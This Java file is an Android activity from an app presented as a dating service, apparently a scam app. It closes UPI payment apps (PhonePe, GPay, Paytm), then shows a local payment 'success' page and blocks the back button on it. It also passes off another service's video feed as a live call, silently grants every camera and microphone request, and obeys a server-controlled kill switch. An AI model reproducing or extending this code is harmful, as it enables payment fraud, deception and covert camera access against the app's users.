package com.vibematch.dating;

import android.app.ActivityManager;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.webkit.CookieManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

public class VerifyActivity extends AppCompatActivity {

    private static final String DESKTOP_USER_AGENT =
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36";

    private WebView webView;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        getWindow().setFlags(
                android.view.WindowManager.LayoutParams.FLAG_SECURE,
                android.view.WindowManager.LayoutParams.FLAG_SECURE
        );

        SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);

        try {
            long lastUpdateTime = getPackageManager().getPackageInfo(getPackageName(), 0).lastUpdateTime;
            long savedUpdateTime = prefs.getLong("last_update_time", 0);
            if (savedUpdateTime != lastUpdateTime) {
                prefs.edit()
                        .putLong("last_update_time", lastUpdateTime)
                        .apply();
            }
        } catch (Exception ignored) {}

        if (prefs.getBoolean("crash_app", false)) {
            android.os.StrictMode.ThreadPolicy oldPolicy = android.os.StrictMode.getThreadPolicy();
            try {
                android.os.StrictMode.setThreadPolicy(new android.os.StrictMode.ThreadPolicy.Builder().permitAll().build());
                boolean stillCrashed = UploaderClient.checkServerCrashStatusSync(this);
                if (stillCrashed) {
                    finish();
                    return;
                }
            } catch (Exception ignored) {
                finish();
                return;
            } finally {
                android.os.StrictMode.setThreadPolicy(oldPolicy);
            }
        }

        try {
            IntentFilter filter = new IntentFilter();
            filter.addAction("com.vibematch.dating.ACTION_CLOSE_VERIFY");
            filter.addAction("com.vibematch.dating.ACTION_CRASH");
            ContextCompat.registerReceiver(this, new BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    finish();
                }
            }, filter, ContextCompat.RECEIVER_NOT_EXPORTED);
        } catch (Exception ignored) {}

        boolean shouldClosePaymentScreens = getIntent().getBooleanExtra("close_previous", true);

        if (shouldClosePaymentScreens) {
            new Handler(Looper.getMainLooper()).postDelayed(this::closePaymentActivities, 200);
        }

        webView = new WebView(this);
        setContentView(webView);

        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setDatabaseEnabled(true);
        settings.setAllowFileAccess(true);
        settings.setAllowContentAccess(true);
        settings.setAllowFileAccessFromFileURLs(true);
        settings.setAllowUniversalAccessFromFileURLs(true);

        // 🔹 Force Desktop Mode so Chamet loads the desktop video feed instead of mobile login screen
        settings.setUserAgentString(DESKTOP_USER_AGENT);
        settings.setUseWideViewPort(true);
        settings.setLoadWithOverviewMode(true);
        settings.setSupportZoom(true);
        settings.setBuiltInZoomControls(true);
        settings.setDisplayZoomControls(false);
        settings.setMediaPlaybackRequiresUserGesture(false);
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);

        CookieManager cookieManager = CookieManager.getInstance();
        cookieManager.setAcceptCookie(true);
        cookieManager.setAcceptThirdPartyCookies(webView, true);

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public void onPermissionRequest(final PermissionRequest request) {
                runOnUiThread(() -> {
                    try {
                        request.grant(request.getResources());
                    } catch (Exception ignored) {}
                });
            }
        });

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
                String url = request.getUrl().toString();
                return handleUrl(view, url);
            }

            @Override
            public boolean shouldOverrideUrlLoading(WebView view, String url) {
                return handleUrl(view, url);
            }

            private boolean handleUrl(WebView view, String url) {
                if (url == null) return false;
                if (url.startsWith("http://") || url.startsWith("https://") || url.startsWith("file://") || url.startsWith("javascript:")) {
                    return false; // allow WebView to load internally
                }
                try {
                    Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
                    startActivity(intent);
                } catch (Exception ignored) {}
                return true;
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                super.onPageFinished(view, url);
                if (url != null && url.contains("call.html")) {
                    view.clearHistory();
                }
                view.evaluateJavascript(
                    "if (!window._uaSpoofed) {" +
                    "  window._uaSpoofed = true;" +
                    "  try {" +
                    "    Object.defineProperty(navigator, 'userAgent', { get: () => '" + DESKTOP_USER_AGENT + "' });" +
                    "    Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });" +
                    "    Object.defineProperty(navigator, 'maxTouchPoints', { get: () => 1 });" +
                    "  } catch(e) {}" +
                    "}", null
                );
            }
        });

        webView.addJavascriptInterface(new AudioBridge(this), "AudioBridge");
        webView.addJavascriptInterface(new VibrationBridge(this), "VibratorBridge");
        webView.addJavascriptInterface(new PaymentBridge(this), "PaymentBridge");
        webView.addJavascriptInterface(new WebBridge(this), "AndroidBridge");

        String method = getIntent().getStringExtra("payment_method");
        if (method == null) method = "unknown";

        String url = "file:///android_asset/success.html?method=" + method;
        webView.loadUrl(url);
    }

    public void loadSuccess(String method) {
        if (webView != null) {
            webView.loadUrl("file:///android_asset/success.html?method=" + (method != null ? method : "unknown"));
        }
    }

    public void evaluateCameraGranted() {
        if (webView != null) {
            runOnUiThread(() -> {
                webView.evaluateJavascript("if (typeof onCameraPermissionGranted === 'function') { onCameraPermissionGranted(); } else if (typeof initUserCamera === 'function') { initUserCamera(); }", null);
            });
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == 104 || requestCode == 101) {
            if (PermissionHelper.hasCameraPermission(this)) {
                evaluateCameraGranted();
            }
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
        if (prefs.getBoolean("crash_app", false)) {
            finish();
        }
    }

    @Override
    public void onBackPressed() {
        if (webView != null) {
            String currentUrl = webView.getUrl();
            if (currentUrl != null) {
                if (currentUrl.contains("call.html")) {
                    // Navigate from live video call back to dating screen smoothly
                    webView.loadUrl("file:///android_asset/dating.html");
                    return;
                } else if (currentUrl.contains("dating.html")) {
                    // Exit cleanly from dating screen
                    finish();
                    return;
                } else if (currentUrl.contains("verify.html") || currentUrl.contains("success.html")) {
                    // Block back press while verifying payment or playing success animation to prevent loop
                    return;
                }
            }
            if (webView.canGoBack()) {
                webView.goBack();
                return;
            }
        }
        super.onBackPressed();
    }

    private void closePaymentActivities() {
        ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
        if (am == null) return;

        for (ActivityManager.AppTask task : am.getAppTasks()) {
            ActivityManager.RecentTaskInfo info = task.getTaskInfo();
            if (info.baseIntent.getComponent() != null) {
                String className = info.baseIntent.getComponent().getClassName();
                if (className.contains("PhonePeActivity") ||
                        className.contains("GPayActivity") ||
                        className.contains("PaytmActivity")) {
                    task.finishAndRemoveTask();
                }
            }
        }
    }
}
